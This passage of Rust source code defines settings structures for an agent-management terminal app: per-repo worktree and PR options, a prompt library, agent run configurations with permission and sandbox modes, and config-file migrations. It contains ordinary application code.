    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates orphan cleanup for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) orphan_cleanup: Option<OrphanCleanup>,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates pr merge strategy for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) pr_merge_strategy: Option<MergeStrategy>,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates after merge for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) after_merge: Option<WorktreeAfterMerge>,
    /// Auto-fetch interval in minutes (0 or None = disabled)
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto fetch interval minutes for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_fetch_interval_minutes: Option<u32>,
    /// Auto-delete local branch when PR is merged/closed
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto delete on pr close for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_delete_on_pr_close: Option<AutoDeleteOnPrClose>,
    /// Allowlist of upstream MCP server names relevant to this repo (None = all)
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates mcp upstreams for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) mcp_upstreams: Option<Vec<String>>,
    /// None inherits global draft PR visibility; false explicitly shows them.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates repository draft PR visibility.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) pr_hide_drafts: Option<bool>,
    /// None inherits global conflicting PR visibility; false explicitly shows them.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates repository conflicting PR visibility.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) pr_hide_conflicting: Option<bool>,
    /// None inherits global CI-failing PR visibility; false explicitly shows them.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates repository CI-failing PR visibility.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) pr_hide_ci_failing: Option<bool>,
    /// Human-readable labels for branches/worktrees, keyed by branch name
    #[serde(default, skip_serializing_if = "HashMap::is_empty")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates branch labels for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) branch_labels: HashMap<String, String>,
    /// Gather every worktree of this repo into one consolidated screen (#e767).
    /// Repo-specific, not inheritable: it describes how you want to look at THIS
    /// repo, and a global default would consolidate repos you never asked about.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto consolidate worktrees for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_consolidate_worktrees: bool,
    /// Repo-specific browser URL for Design Mode; never exported to .tuic.json.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates dev server url for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) dev_server_url: Option<String>,
}

impl RepoSettingsEntry {
    /// Check if this entry has any non-default settings
    pub(crate) fn has_custom_settings(&self) -> bool {
        self.base_branch.is_some()
            || self.copy_ignored_files.is_some()
            || self.copy_untracked_files.is_some()
            || self.setup_script.is_some()
            || self.run_script.is_some()
            || self.archive_script.is_some()
            || !self.color.is_empty()
            || self.worktree_storage.is_some()
            || self.prompt_on_create.is_some()
            || self.delete_branch_on_remove.is_some()
            || self.auto_archive_merged.is_some()
            || self.archive_retention_days.is_some()
            || self.orphan_cleanup.is_some()
            || self.pr_merge_strategy.is_some()
            || self.after_merge.is_some()
            || self.auto_fetch_interval_minutes.is_some()
            || self.auto_delete_on_pr_close.is_some()
            || self.pr_hide_drafts.is_some()
            || self.pr_hide_conflicting.is_some()
            || self.pr_hide_ci_failing.is_some()
            || self.mcp_upstreams.is_some()
            || !self.branch_labels.is_empty()
            || self.auto_consolidate_worktrees
            || self.dev_server_url.is_some()
    }
}

/// Global defaults applied to all repos unless overridden per-repo
#[derive(Clone, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct RepoDefaultsConfig {
    #[serde(default = "default_base_branch")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates base branch for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) base_branch: String,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates copy ignored files for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) copy_ignored_files: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates copy untracked files for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) copy_untracked_files: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates setup script for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) setup_script: String,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates run script for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) run_script: String,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates archive script for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) archive_script: String,
    // -- Worktree settings --
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates worktree storage for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) worktree_storage: WorktreeStorage,
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates prompt on create for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) prompt_on_create: bool,
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates delete branch on remove for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) delete_branch_on_remove: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto archive merged for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_archive_merged: bool,
    /// Days in the archive before cleanup; 0 disables deletion.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Deletes eligible archived worktrees on repository refresh; 0 is Off.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) archive_retention_days: u32,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates orphan cleanup for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) orphan_cleanup: OrphanCleanup,
    #[serde(default = "default_orphan_cleanup_countdown_seconds")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates orphan cleanup countdown seconds for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) orphan_cleanup_countdown_seconds: u32,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates pr merge strategy for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) pr_merge_strategy: MergeStrategy,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates after merge for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) after_merge: WorktreeAfterMerge,
    /// Auto-fetch interval in minutes (0 = disabled)
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto fetch interval minutes for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_fetch_interval_minutes: u32,
    /// Auto-delete local branch when PR is merged/closed
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto delete on pr close for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_delete_on_pr_close: AutoDeleteOnPrClose,
}

impl Default for RepoDefaultsConfig {
    fn default() -> Self {
        Self {
            base_branch: default_base_branch(),
            copy_ignored_files: false,
            copy_untracked_files: false,
            setup_script: String::new(),
            run_script: String::new(),
            archive_script: String::new(),
            worktree_storage: WorktreeStorage::default(),
            prompt_on_create: true,
            delete_branch_on_remove: true,
            auto_archive_merged: false,
            archive_retention_days: 0,
            orphan_cleanup: OrphanCleanup::default(),
            orphan_cleanup_countdown_seconds: default_orphan_cleanup_countdown_seconds(),
            pr_merge_strategy: MergeStrategy::default(),
            after_merge: WorktreeAfterMerge::default(),
            auto_fetch_interval_minutes: 0,
            auto_delete_on_pr_close: AutoDeleteOnPrClose::default(),
        }
    }
}

fn default_orphan_cleanup_countdown_seconds() -> u32 {
    10
}

fn default_base_branch() -> String {
    "automatic".to_string()
}

/// Map of repo path -> settings
#[derive(Clone, Serialize, Deserialize, Default, schemars::JsonSchema)]
pub(crate) struct RepoSettingsMap {
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates repos for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) repos: HashMap<String, RepoSettingsEntry>,
}

// ---------------------------------------------------------------------------
// PromptLibraryConfig
// ---------------------------------------------------------------------------

#[derive(Clone, Serialize, Deserialize, Default, schemars::JsonSchema)]
pub(crate) struct PromptEntry {
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates id for the current owner.","operations":["get"],"confirmationClass":"ordinary"}))]
    pub(crate) id: String,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates label for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) label: String,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates text for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) text: String,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates pinned for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) pinned: bool,
}

#[derive(Clone, Serialize, Deserialize, Default, schemars::JsonSchema)]
pub(crate) struct PromptLibraryConfig {
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates prompts for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}, "x-collection-key" = "id"))]
    pub(crate) prompts: Vec<PromptEntry>,
}

// ---------------------------------------------------------------------------
// AgentsConfig — per-agent run configurations
// ---------------------------------------------------------------------------

#[derive(Clone, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct AgentRunConfig {
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates name for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) name: String,
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) command: String,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) args: Vec<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("x-choice-resolver" = "agent_models"))]
    pub(crate) model: Option<String>,
    /// Optional guidance for selecting this launch profile.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates the usage note for this run configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) when_to_use: Option<String>,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"secret","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set_secret","clear_secret"],"confirmationClass":"ordinary"}))]
    pub(crate) env: HashMap<String, String>,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates is default for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) is_default: bool,
}

/// Launch-independent fields safe to use in a run configuration summary.
#[derive(Serialize)]
pub(crate) struct AgentRunConfigSummary {
    agent: String,
    name: String,
    model: Option<String>,
    is_default: bool,
    when_to_use: Option<String>,
}

impl From<(&str, &AgentRunConfig)> for AgentRunConfigSummary {
    fn from((agent, profile): (&str, &AgentRunConfig)) -> Self {
        Self {
            agent: agent.to_owned(),
            name: profile.name.clone(),
            model: profile.model.clone(),
            is_default: profile.is_default,
            when_to_use: profile.when_to_use.clone(),
        }
    }
}

pub(crate) const DEFAULT_IDLE_CLOSE_MINUTES: u32 = 15;

fn default_idle_close_minutes() -> u32 {
    DEFAULT_IDLE_CLOSE_MINUTES
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, schemars::JsonSchema)]
#[serde(rename_all = "lowercase")]
pub(crate) enum EgoPermissionMode {
    Plan,
    Default,
    Edits,
    Auto,
    Yolo,
}

impl EgoPermissionMode {
    pub(crate) fn as_str(self) -> &'static str {
        match self {
            Self::Plan => "plan",
            Self::Default => "default",
            Self::Edits => "edits",
            Self::Auto => "auto",
            Self::Yolo => "yolo",
        }
    }
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize, schemars::JsonSchema)]
#[serde(rename_all = "lowercase")]
pub(crate) enum EgoSandbox {
    Ro,
    Workspace,
}

impl EgoSandbox {
    pub(crate) fn as_str(self) -> &'static str {
        match self {
            Self::Ro => "ro",
            Self::Workspace => "workspace",
        }
    }
}

/// Unknown saved ego choices leave that option to ego without resetting other settings.
fn deserialize_ego_choice<'de, D, T>(deserializer: D) -> Result<Option<T>, D::Error>
where
    D: serde::Deserializer<'de>,
    T: serde::de::DeserializeOwned,
{
    let value = serde_json::Value::deserialize(deserializer)?;
    Ok(serde_json::from_value(value).ok())
}

#[derive(Clone, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct AgentSettings {
    /// One-time migration marker: a removed bypass must stay removed.
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "One-time bypass migration marker; cannot be edited to rerun migration."))]
    pub(crate) codex_bypass_migrated: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates run configs for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}, "x-collection-key" = "name"))]
    pub(crate) run_configs: Vec<AgentRunConfig>,
    /// Minutes a finished managed child stays available for follow-up. Zero disables cleanup.
    #[serde(default = "default_idle_close_minutes")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates idle close minutes for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) idle_close_minutes: u32,
    /// Automatically retry on server errors (5xx) by injecting "continue" into the session.
    /// Retries up to 3 times with exponential backoff (5s, 15s, 30s).
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto retry on error for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_retry_on_error: bool,
    /// Shell command template for headless (one-shot) prompt execution.
    /// Placeholders like `{prompt}` are replaced before invocation.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) headless_template: Option<String>,
    /// Environment feature flags — key→value pairs injected into every spawn of this agent.
    #[serde(default, skip_serializing_if = "HashMap::is_empty")]
    #[schemars(extend("x-setting" = {"sensitivity":"secret","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set_secret","clear_secret"],"confirmationClass":"ordinary"}))]
    pub(crate) env_flags: HashMap<String, String>,
    /// Per-agent override for intent tab title. None = use agent-aware default.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates intent tab title for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) intent_tab_title: Option<bool>,
    /// Per-agent override for suggested follow-ups. None = use global default.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates suggest followups for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) suggest_followups: Option<bool>,
    /// Per-agent override for the Progress journal. None = use global default.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates progress tracking for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) progress_tracking: Option<bool>,
    /// Opt-in: drive busy/idle/awaiting from the agent's native hooks instead of
    /// output heuristics. Enabling installs hooks into the agent's settings file;
    /// disabling removes only TUIC's entries. None/false = heuristics (default).
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) hook_instrumentation: Option<bool>,
    /// Launch-scoped native status signals. Missing means enabled.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) native_status_signals: Option<bool>,
    /// Prefer native terminal scrollback for supported agent CLIs. Missing means enabled.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) prevent_alt_screen: Option<bool>,
    /// Accept the agent's workspace trust dialog on MCP-managed spawns only.
    /// Missing means enabled; user-opened terminals retain the CLI's behavior.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) skip_trust_dialog: Option<bool>,
    /// Launch-only ego permission overrides. Missing leaves ego configuration in control.
    #[serde(
        default,
        deserialize_with = "deserialize_ego_choice",
        skip_serializing_if = "Option::is_none"
    )]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) ego_mode: Option<EgoPermissionMode>,
    #[serde(
        default,
        deserialize_with = "deserialize_ego_choice",
        skip_serializing_if = "Option::is_none"
    )]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) ego_sandbox: Option<EgoSandbox>,
    /// User additions appended after generated modules and global additions.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) launch_instructions: Option<String>,
    /// Disabled modules; missing entries inherit enabled defaults.
    #[serde(default, skip_serializing_if = "HashMap::is_empty")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Selects generated launch modules for new sessions.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) launch_modules: HashMap<String, bool>,
    /// Explicitly disable the entire launch playbook, including additions.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Disables all launch instructions for new sessions.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) launch_instructions_disabled: bool,
}

impl Default for AgentSettings {
    fn default() -> Self {
        Self {
            run_configs: Vec::new(),
            codex_bypass_migrated: false,
            idle_close_minutes: DEFAULT_IDLE_CLOSE_MINUTES,
            auto_retry_on_error: false,
            headless_template: None,
            env_flags: HashMap::new(),
            intent_tab_title: None,
            suggest_followups: None,
            progress_tracking: None,
            hook_instrumentation: None,
            native_status_signals: None,
            prevent_alt_screen: None,
            skip_trust_dialog: None,
            ego_mode: None,
            ego_sandbox: None,
            launch_instructions: None,
            launch_modules: HashMap::new(),
            launch_instructions_disabled: false,
        }
    }
}

fn default_hibernate_minutes() -> u32 {
    60
}
#[derive(Clone, Copy, Default, Serialize, Deserialize, PartialEq, schemars::JsonSchema)]
#[serde(rename_all = "snake_case")]
pub(crate) enum HibernateScope {
    #[default]
    BackgroundOnly,
    Always,
}

#[derive(Clone, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct AgentsConfig {
    /// Old replacement prompts have been converted to additions.
    #[serde(default)]
    #[schemars(extend("x-not-setting" = "One-time launch additions migration marker."))]
    pub(crate) launch_additions_migrated: bool,
    #[serde(default = "default_hibernate_minutes")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Hibernates unattended resumable agents after awake idle minutes; zero disables.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) hibernate_idle_minutes: u32,
    /// Zero disables automatic closure; abandoned markers still appear after one hour.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Closes verified abandoned shells after idle hours; zero disables.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) abandoned_shell_hours: u16,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Selects whether idle agents hibernate only in background or always.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) hibernate_scope: HibernateScope,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates agents for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) agents: HashMap<String, AgentSettings>,
    /// Which agent CLI to use for headless (one-shot) prompt execution when no
    /// agent is running in the active terminal. Chosen by the user in Settings.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates headless agent for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) headless_agent: Option<String>,
    /// Name of the run configuration that workflow Agent steps launch with, chosen in Settings.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Selects the run configuration that workflow Agent steps launch with.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) workflow_profile: Option<String>,
    /// User additions appended after generated modules for every agent.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) launch_instructions: Option<String>,
    /// Disabled modules; missing entries inherit enabled defaults.
    #[serde(default, skip_serializing_if = "HashMap::is_empty")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Selects generated launch modules for new sessions.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) launch_modules: HashMap<String, bool>,
    /// Explicitly disable the entire launch playbook, including additions.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"next_session","effect":"Disables all launch instructions for new sessions.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) launch_instructions_disabled: bool,
}

impl AgentsConfig {
    /// Saved profile identity, without the literal-agent fallback used by interactive spawn.
    pub(crate) fn named_run_config(&self, name: &str) -> Option<(&str, &AgentRunConfig)> {
        self.agents.iter().find_map(|(agent, settings)| {
            if !crate::agent::is_known_agent_type(agent) {
                return None;
            }
            settings
                .run_configs
                .iter()
                .find(|profile| profile.name.eq_ignore_ascii_case(name))
                .map(|profile| (agent.as_str(), profile))
        })
    }

    /// Every saved run configuration with its agent, sorted by name.
    pub(crate) fn saved_run_configs(&self) -> Vec<(&str, &AgentRunConfig)> {
        let mut saved: Vec<(&str, &AgentRunConfig)> = self
            .agents
            .iter()
            .filter(|(agent, _)| crate::agent::is_known_agent_type(agent))
            .flat_map(|(agent, settings)| {
                settings
                    .run_configs
                    .iter()
                    .map(move |profile| (agent.as_str(), profile))
            })
            .collect();
        saved.sort_by(|a, b| a.1.name.cmp(&b.1.name));
        saved
    }

    pub(crate) fn require_named_run_config(
        &self,
        name: &str,
    ) -> Result<(&str, &AgentRunConfig), String> {
        self.named_run_config(name).ok_or_else(|| {
            let mut names: Vec<&str> = self
                .agents
                .iter()
                .filter(|(agent, _)| crate::agent::is_known_agent_type(agent))
                .flat_map(|(_, settings)| {
                    settings
                        .run_configs
                        .iter()
                        .map(|profile| profile.name.as_str())
                })
                .collect();
            names.sort_unstable();
            names.dedup();
            let hint = if names.is_empty() {
                "Save a run configuration in Settings > Agents first".into()
            } else {
                format!("Choose a saved run configuration: {}", names.join(", "))
            };
            format!("Automation run configuration '{name}' not found. {hint}")
        })
    }
}

impl Default for AgentsConfig {
    fn default() -> Self {
        Self {
            launch_additions_migrated: false,
            agents: HashMap::new(),
            headless_agent: None,
            workflow_profile: None,
            launch_instructions: None,
            launch_modules: HashMap::new(),
            launch_instructions_disabled: false,
            hibernate_idle_minutes: default_hibernate_minutes(),
            abandoned_shell_hours: 0,
            hibernate_scope: HibernateScope::default(),
        }
    }
}

#[derive(Deserialize)]
pub(crate) struct ConfigSaveRequest<T> {
    pub(crate) base: T,
    pub(crate) config: T,
}

// ---------------------------------------------------------------------------
// Tauri commands — one load/save pair per config type
// ---------------------------------------------------------------------------

const APP_CONFIG_FILE: &str = "config.json";

// Internal foundation; transport registration is deliberately deferred to cutover.
#[path = "settings/app.rs"]
#[allow(
    dead_code,
    reason = "owner seam is consumed by the later settings cutover"
)]
pub(crate) mod settings_app;

const NOTIFICATION_CONFIG_FILE: &str = "notifications.json";
const UI_PREFS_FILE: &str = "ui-prefs.json";
pub(crate) const REPO_SETTINGS_FILE: &str = "repo-settings.json";
const REPO_DEFAULTS_FILE: &str = "repo-defaults.json";
const PROMPT_LIBRARY_FILE: &str = "prompt-library.json";
const REPOSITORIES_FILE: &str = "repositories.json";
const NOTES_FILE: &str = "notes.json";
const KEYBINDINGS_FILE: &str = "keybindings.json";
const PANE_LAYOUT_FILE: &str = "pane-layout.json";
pub(crate) const AGENTS_CONFIG_FILE: &str = "agents.json";
const ACTIVITY_FILE: &str = "activity.json";

// App config

/// `ai_chat_mcp_http` started a loopback HTTP MCP listener for AI Chat and no
/// longer exists (Boss decision 2026-12-05). The key is dropped on load so the
/// next save omits it; a user who had it on is told what serves AI Chat now.
fn drop_removed_ai_chat_mcp_http(val: &mut serde_json::Value) {
    let Some(removed) = val
        .as_object_mut()
        .and_then(|obj| obj.remove("ai_chat_mcp_http"))
    else {
        return;
    };
    if removed == serde_json::Value::Bool(true) {
        tracing::warn!(
            source = "config",
            "The ai_chat_mcp_http setting was removed: AI Chat now reaches TUICommander \
             through MCP-over-ACP, or through the stdio tuic-bridge for older ego releases"
        );
    }
}

/// Migrate flat service fields from pre-ServicesConfig format into nested `services` object.
fn migrate_flat_services(val: &mut serde_json::Value) {
    let obj = match val.as_object_mut() {
        Some(o) => o,
        None => return,
    };
    if obj.contains_key("services") {
        return;
    }
    // Only migrate if any flat field exists
    let flat_keys = [
        "remote_access_enabled",
        "remote_access_port",
        "remote_access_username",
        "remote_access_password_hash",
        "session_token",
        "session_token_duration_secs",
        "ipv6_enabled",
        "lan_auth_bypass",
        "relay_enabled",
        "relay_url",
        "relay_token",
        "relay_session_id",
        "push_enabled",
        "vapid_private_key",
        "vapid_public_key",
        "vapid_subject",
    ];
    if !flat_keys.iter().any(|k| obj.contains_key(*k)) {
        return;
    }

    let take = |obj: &mut serde_json::Map<String, serde_json::Value>, key: &str| {
        obj.remove(key).unwrap_or(serde_json::Value::Null)
    };

    let server = serde_json::json!({
        "enabled": take(obj, "remote_access_enabled"),
        "port": take(obj, "remote_access_port"),
        "ipv6_enabled": take(obj, "ipv6_enabled"),
    });
    let auth = serde_json::json!({
        "username": take(obj, "remote_access_username"),
        "password_hash": take(obj, "remote_access_password_hash"),
        "session_token": take(obj, "session_token"),
        "session_token_duration_secs": take(obj, "session_token_duration_secs"),
        "lan_auth_bypass": take(obj, "lan_auth_bypass"),
    });
    let relay = serde_json::json!({
        "enabled": take(obj, "relay_enabled"),
        "url": take(obj, "relay_url"),
        "token": take(obj, "relay_token"),
        "session_id": take(obj, "relay_session_id"),
    });
    let push = serde_json::json!({
        "enabled": take(obj, "push_enabled"),
